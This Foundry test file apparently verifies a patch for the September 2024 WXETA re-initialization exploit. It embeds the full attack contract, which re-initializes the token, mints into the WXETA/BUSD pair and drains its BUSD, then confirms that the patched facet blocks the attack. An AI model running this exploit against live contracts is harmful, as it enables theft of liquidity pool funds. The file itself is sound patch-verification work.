// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the WXETA (Sep 2024) re-initialization exploit.
//
// The fix (patch/fix.diff): WXETA.initialize() sets `s.initialized = true` (the line
// the original forgot) and refuses to run once the facet already has an owner. The
// patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/WXETA.sol)
// compiled with the on-chain facet's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. It is etched over the WXETA facet that the WXetaDiamond proxy
// delegatecalls; the diamond and its storage are untouched.
//
// Run offline: _shared/run_poc.sh 2024-09-WXETA_exp --match-path test/WXETA_patch.sol -vv

address constant WXETA_DIAMOND = 0x05c2dD9cf547C6cCCF91245346E6E1BC9926cae7;
address constant WXETA_FACET = 0x7c83Dc9221CfD48aC760710B7f1Cd7b76fF6Fcc2;
address constant PAIR = 0xF5a32e5E54a771B9d3C853143db74449B721C03B;
address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant TIP = 0x4848489f0b2BEdd788c696e2D79b6b69D7484848;
address constant ATTACKER = 0x57ecF40B596274a985967e3F698437aE0a9600A0;

interface IWXETA {
    function initialize(uint256 max) external;
    function mint(address receiver, uint256 amount) external returns (bool);
    function setAuthorized(address who, bool status) external;
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address who) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function maxSupply() external view returns (uint256);
    function owner() external view returns (address);
    function authorized(address who) external view returns (bool);
}

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

/// The DeFiHackLabs attack contract from test/WXETA_exp.sol, verbatim: the whole attack
/// runs in its constructor.
contract WXETAAttacker {
    constructor() {
        IWXETA(WXETA_DIAMOND).initialize(type(uint256).max);
        IWXETA(WXETA_DIAMOND).mint(PAIR, 1000000000000000 * 1e18);

        uint256 balPair = IERC20Min(BUSD).balanceOf(PAIR);
        (bool s1,) = PAIR.call(
            abi.encodeWithSelector(
                bytes4(keccak256("swap(uint256,uint256,address,bytes)")), 0, balPair - 1e18, address(this), bytes("")
            )
        );
        require(s1);
        IERC20Min(BUSD).approve(ROUTER, type(uint256).max);

        uint256 bal = IERC20Min(BUSD).balanceOf(address(this));
        address[] memory path = new address[](2);
        path[0] = BUSD;
        path[1] = WBNB;
        (bool s2,) = ROUTER.call(
            abi.encodeWithSelector(
                bytes4(keccak256("swapExactTokensForETH(uint256,uint256,address[],address,uint256)")),
                bal,
                0,
                path,
                address(this),
                block.timestamp
            )
        );
        require(s2);
        payable(TIP).call{value: 10 ** 16}("");
        selfdestruct(payable(msg.sender));
    }
}

contract WXETAPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x7c83dc9221cfd48ac760710b7f1cd7b76ff6fcc2.hex";
    IWXETA constant WXETA = IWXETA(WXETA_DIAMOND);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 42284161);
        vm.label(WXETA_DIAMOND, "WXetaDiamond");
        vm.label(WXETA_FACET, "WXETA facet");
        vm.label(PAIR, "WXETA/BUSD pair");
    }

    function _patchedCode() internal view returns (bytes memory) {
        return vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
    }

    function _applyPatch() internal {
        vm.etch(WXETA_FACET, _patchedCode());
    }

    // WXETA diamond storage: struct at keccak256("wxeta.facet"); field slots below.
    bytes32 constant NS = 0xb143160265a9e359cc1c657916955958a34cf95de1779627bdd0ce8334ab57c9;
    uint256 constant SLOT_OWNER = uint256(NS) + 2; // uint8 decimals | address owner | bool initialized
    uint256 constant SLOT_MAX_SUPPLY = uint256(NS) + 3;
    uint256 constant SLOT_TOTAL_SUPPLY = uint256(NS) + 4;
    // The original attack contract's CREATE address is already taken in the offline snapshot
    // (CreateCollision, the same pre-existing failure as test/WXETA_exp.sol), so deploy it with CREATE2.
    bytes32 constant SALT = keccak256("WXETA patch test");

    function _facetOwner() internal view returns (address) {
        return address(uint160(uint256(vm.load(WXETA_DIAMOND, bytes32(SLOT_OWNER))) >> 8));
    }

    function _facetInitializedFlag() internal view returns (bool) {
        return (uint256(vm.load(WXETA_DIAMOND, bytes32(SLOT_OWNER))) >> 168) & 0xff != 0;
    }

    function _maxSupply() internal view returns (uint256) {
        return uint256(vm.load(WXETA_DIAMOND, bytes32(SLOT_MAX_SUPPLY)));
    }

    function _totalSupply() internal view returns (uint256) {
        return uint256(vm.load(WXETA_DIAMOND, bytes32(SLOT_TOTAL_SUPPLY)));
    }

    /// The offline snapshot only holds the storage the original attack touched. The honest
    /// flow below also needs these slots; the values are the real on-chain values at block
    /// 42,284,161 (eth_getStorageAt on the diamond): the diamond's selector -> facet entries
    /// for transfer / setAuthorized / authorized, and the facet's authorized[deployer] = true.
    function _restoreHonestFlowState() internal {
        bytes32 facetsBase = keccak256("solidstate.contracts.storage.DiamondBase");
        bytes32 facetWord = bytes32(uint256(uint160(WXETA_FACET)) << 96);
        vm.store(WXETA_DIAMOND, keccak256(abi.encode(bytes4(0xa9059cbb), facetsBase)), facetWord | bytes32(uint256(0x19)));
        vm.store(WXETA_DIAMOND, keccak256(abi.encode(bytes4(0x711bf9b2), facetsBase)), facetWord | bytes32(uint256(0x16)));
        vm.store(WXETA_DIAMOND, keccak256(abi.encode(bytes4(0xb9181611), facetsBase)), facetWord | bytes32(uint256(0x0e)));
        vm.store(
            WXETA_DIAMOND,
            0xb51733a871f9f43efd80451b0ae469d287ebc469b763ed6d5e8e956b8be5d80e, // authorized[0xb071...9efd]
            bytes32(uint256(1))
        );
    }

    function _attack() internal {
        vm.startPrank(ATTACKER, ATTACKER);
        new WXETAAttacker{salt: SALT}();
        vm.stopPrank();
    }

    /// Control: on the original facet the attacker re-initializes, mints into the pair and drains it.
    function test_vulnerable_reinitializeDrainsPair() public {
        uint256 pairBusdBefore = IERC20Min(BUSD).balanceOf(PAIR);
        uint256 attackerBefore = ATTACKER.balance;
        _attack();
        emit log_named_address("vulnerable: facet owner after", _facetOwner());
        emit log_named_decimal_uint("vulnerable: pair BUSD before", pairBusdBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair BUSD after", IERC20Min(BUSD).balanceOf(PAIR), 18);
        emit log_named_decimal_uint("vulnerable: attacker BNB after", ATTACKER.balance, 18);
        assertEq(IERC20Min(BUSD).balanceOf(PAIR), 1e18, "pair left with 1 BUSD");
        assertGt(ATTACKER.balance, attackerBefore + 80 ether, "attacker profits > 80 BNB");
    }

    /// The patched facet: the same attack reverts at initialize(); nothing is minted or drained.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        address ownerBefore = _facetOwner();
        uint256 supplyBefore = _totalSupply();
        uint256 capBefore = _maxSupply();
        uint256 pairBusdBefore = IERC20Min(BUSD).balanceOf(PAIR);
        uint256 pairWxetaBefore = WXETA.balanceOf(PAIR);
        uint256 attackerBefore = ATTACKER.balance;

        vm.startPrank(ATTACKER, ATTACKER);
        vm.expectRevert(bytes("WXETA: already initialized"));
        new WXETAAttacker{salt: SALT}();
        vm.stopPrank();

        emit log_named_address("patched: facet owner", _facetOwner());
        emit log_named_decimal_uint("patched: max supply", _maxSupply(), 18);
        emit log_named_decimal_uint("patched: pair BUSD", IERC20Min(BUSD).balanceOf(PAIR), 18);
        emit log_named_decimal_uint("patched: attacker BNB", ATTACKER.balance, 18);
        assertEq(_facetOwner(), ownerBefore, "owner unchanged");
        assertEq(_totalSupply(), supplyBefore, "nothing minted");
        assertEq(_maxSupply(), capBefore, "cap unchanged");
        assertEq(WXETA.balanceOf(PAIR), pairWxetaBefore, "pair WXETA unchanged");
        assertEq(IERC20Min(BUSD).balanceOf(PAIR), pairBusdBefore, "pair keeps its BUSD");
        assertEq(ATTACKER.balance, attackerBefore, "attacker gains nothing");
    }

    /// The patched facet still works for its real owner and holders: the owner authorizes a
    /// minter, the minter mints within the cap, holders transfer; re-initialization is refused.
    function test_patched_ownerMintAndTransfersStillWork() public {
        _applyPatch();
        _restoreHonestFlowState();
        address owner = _facetOwner();
        assertEq(owner, 0xB071BaC7A7139a5427B234BeF33Da5c9b61b9Efd, "deployer initialized the facet");
        assertFalse(_facetInitializedFlag(), "the original code never set the flag");
        address minter = makeAddr("minter");
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");

        vm.prank(owner);
        WXETA.setAuthorized(minter, true);
        assertTrue(WXETA.authorized(minter), "minter authorized by owner");

        uint256 supplyBefore = _totalSupply();
        vm.prank(minter);
        WXETA.mint(alice, 1000e18);
        assertEq(WXETA.balanceOf(alice), 1000e18, "alice minted");
        assertEq(_totalSupply(), supplyBefore + 1000e18, "supply grows by the mint");

        vm.prank(alice);
        WXETA.transfer(bob, 400e18);
        assertEq(WXETA.balanceOf(alice), 600e18);
        assertEq(WXETA.balanceOf(bob), 400e18);

        // the cap set at the real initialization still applies
        vm.prank(minter);
        vm.expectRevert(bytes("Mint exceeds maximum supply"));
        WXETA.mint(alice, _maxSupply());

        // not even the owner can re-run initialize() to change the cap
        vm.prank(owner);
        vm.expectRevert(bytes("WXETA: already initialized"));
        WXETA.initialize(type(uint256).max);
    }

    /// On a fresh deployment the restored flag alone makes initialize() one-shot.
    function test_patched_freshDeploymentInitializesOnce() public {
        address fresh = makeAddr("freshWXETA");
        vm.etch(fresh, _patchedCode());
        address deployer = makeAddr("deployer");

        vm.prank(deployer);
        IWXETA(fresh).initialize(1_000_000e18);
        assertEq(IWXETA(fresh).owner(), deployer);
        assertTrue(IWXETA(fresh).authorized(deployer));
        assertEq(IWXETA(fresh).maxSupply(), 1_000_000e18);

        vm.prank(ATTACKER);
        vm.expectRevert(bytes("WXETA: already initialized"));
        IWXETA(fresh).initialize(type(uint256).max);
        assertEq(IWXETA(fresh).owner(), deployer, "owner unchanged");
    }
}
